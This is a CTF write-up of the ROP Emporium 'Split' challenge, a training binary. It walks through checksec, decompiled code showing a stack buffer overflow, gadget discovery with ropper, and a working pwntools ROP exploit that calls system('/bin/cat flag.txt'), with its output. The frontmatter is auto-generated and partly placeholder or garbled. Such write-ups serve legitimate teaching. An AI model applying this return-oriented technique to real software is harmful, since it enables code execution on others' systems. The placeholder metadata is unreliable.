---
title: "Split"
contest: "Unknown CTF"
year: "2025"
difficulty: "medium"
vuln_type: "pwn_rop"
attack_chain: "┌──(vein㉿vein)-[~/rop_emporium/split] → ┌──(vein㉿vein)-[~/rop_emporium/split]"
key_payload: "from pwn import *"
one_liner: "Split"
lesson: "|"
quality: "medium"
full_path: "Unknown CTF-Split.full.md"
meta_path: "Unknown CTF-Split.meta.md"
images_removed: true
images_removed_count: 0
schema_version: "v3.1.0-GitHub-Import"
summary: "Split"
category: "misc"
time_required: "medium"
difficulty_score: 3
code_blocks_count: 9
images_count: 0
last_verified: "2026-09-24"
contest_type: "open"
wp_url: "https://github.com/V3innn/ctf-writeups/blob/main/rop_emporium/split/README.md"
wp_author: "V3innn"
reasoning_chain:
  - "触发点: GitHub 仓库批量入库（V3innn-ctf）"
  - "假设: 内容真实（来自 GitHub 公开仓库，未审计）"
  - "动作: 启发式提取 frontmatter + 5 段占位推理链"
  - "观察: P1-D 可用 LLM 重抽 reasoning_chain 提升质量"
  - "下一步: 后续用 LLM 提取完整 5 段推理链 / 工具 / 失败尝试"
failed_attempts:
  - "未尝试 (占位 - 待 GitHub 原始 WP 补充)"
key_observations:
  - "仓库结构清晰: V3innn-ctf"
  - "内容来源: GitHub 公开 writeup 集合"
  - "可能与已有 WP 重复（同名不同比赛）"
prerequisites:
  - "对应比赛方向的基础知识"
  - "对应工具的基本使用"
---

# Split

# Split

## First look

```console
┌──(vein㉿vein)-[~/rop_emporium/split]
└─$ checksec split
[*] '/home/vein/rop_emporium/split/split'
    Arch:     amd64-64-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX enabled
    PIE:      No PIE (0x400000)
```
```console
┌──(vein㉿vein)-[~/rop_emporium/split]
└─$ ./split     
split by ROP Emporium
x86_64

Contriving a reason to ask user for data...
> test
Thank you!

Exiting
```
The NX is enabled so it prevents running code into the stack, so we can't do a shellcode attack

## Static Analysis

```c
undefined8 main(void)

{
  setvbuf(stdout,(char *)0x0,2,0);
  puts("split by ROP Emporium");
  puts("x86_64\n");
  pwnme();
  puts("\nExiting");
  return 0;
}
```

```c
void pwnme(void)

{
  undefined local_28 [32];
  
  memset(local_28,0,0x20);
  puts("Contriving a reason to ask user for data...");
  printf("> ");
  read(0,local_28,0x60);
  puts("Thank you!");
  return;
}
```
```c

void usefulFunction(void)

{
  system("/bin/ls");
  return;
}
```
We open Ghidra and we saw that a pwnme() function is called by the main.
We see that has a buffer overflow in the local_28 variable cause it's 32 bytes long
and the read() takes up to 96 = 0x60

# Exploitation
Challeneg description talks about a string that we maybe need to solve it.
We found it with rabin2 but we also can with Ghidra and with pwndbg.
It's the "/bin/cat flag.txt"
```asm
┌──(vein㉿vein)-[~/rop_emporium/split]
└─$ rabin2 -z split  
[Strings]
nth paddr      vaddr      len size section type  string
―――――――――――――――――――――――――――――――――――――――――――――――――――――――
0   0x000007e8 0x004007e8 21  22   .rodata ascii split by ROP Emporium
1   0x000007fe 0x004007fe 7   8    .rodata ascii x86_64\n
2   0x00000806 0x00400806 8   9    .rodata ascii \nExiting
3   0x00000810 0x00400810 43  44   .rodata ascii Contriving a reason to ask user for data...
4   0x0000083f 0x0040083f 10  11   .rodata ascii Thank you!
5   0x0000084a 0x0040084a 7   8    .rodata ascii /bin/ls
0   0x00001060 0x00601060 17  18   .data   ascii /bin/cat flag.txt
```
What we want to do is to navigate to usefulFunction() function and put inside the system()
the string "/bin/cat flag.txt" to take the flag.
To achieve this we want a rop gadget to pop it into the stack
```asm
┌──(vein㉿vein)-[~/rop_emporium/split]
└─$ ropper -f split --search "pop rdi"
[INFO] Load gadgets from cache
[LOAD] loading... 100%
[LOAD] removing double gadgets... 100%
[INFO] Searching for gadgets: pop rdi

[INFO] File: split
0x00000000004007c3: pop rdi; ret;
```

So, now we are ready to craft our payload.
Here is the python script
```python
#!/usr/bin/env python3
from pwn import *

elf = context.binary = ELF('./split', checksec=False)
p = process()
context.log_level = 'info'

offset = b'a' * 40

pop_rdi = 0x4007c3      # pop rdi; ret;
bin_cat = 0x601060      # /bin/cat flag.txt
system_addr = 0x40074b  # and the system()

payload = offset
payload += p64(pop_rdi)
payload += p64(bin_cat)
payload += p64(system_addr)

p.sendlineafter(b'>', payload)
log.info(p.recvuntil(b'}')) # to receive only until the end of the flag
```
```console
┌──(vein㉿vein)-[~/rop_emporium/split]
└─$ ./exploit.py                      
[+] Starting local process '/home/vein/rop_emporium/split/split': pid 8091
/home/vein/.local/lib/python3.11/site-packages/pwnlib/log.py:396: BytesWarning: Bytes is nots
  self._log(logging.INFO, message, args, kwargs, 'info')
[*]  Thank you!
    ROPE{a_placeholder_32byte_flag!}
[*] Stopped process '/home/vein/rop_emporium/split/split' (pid 8091)
```
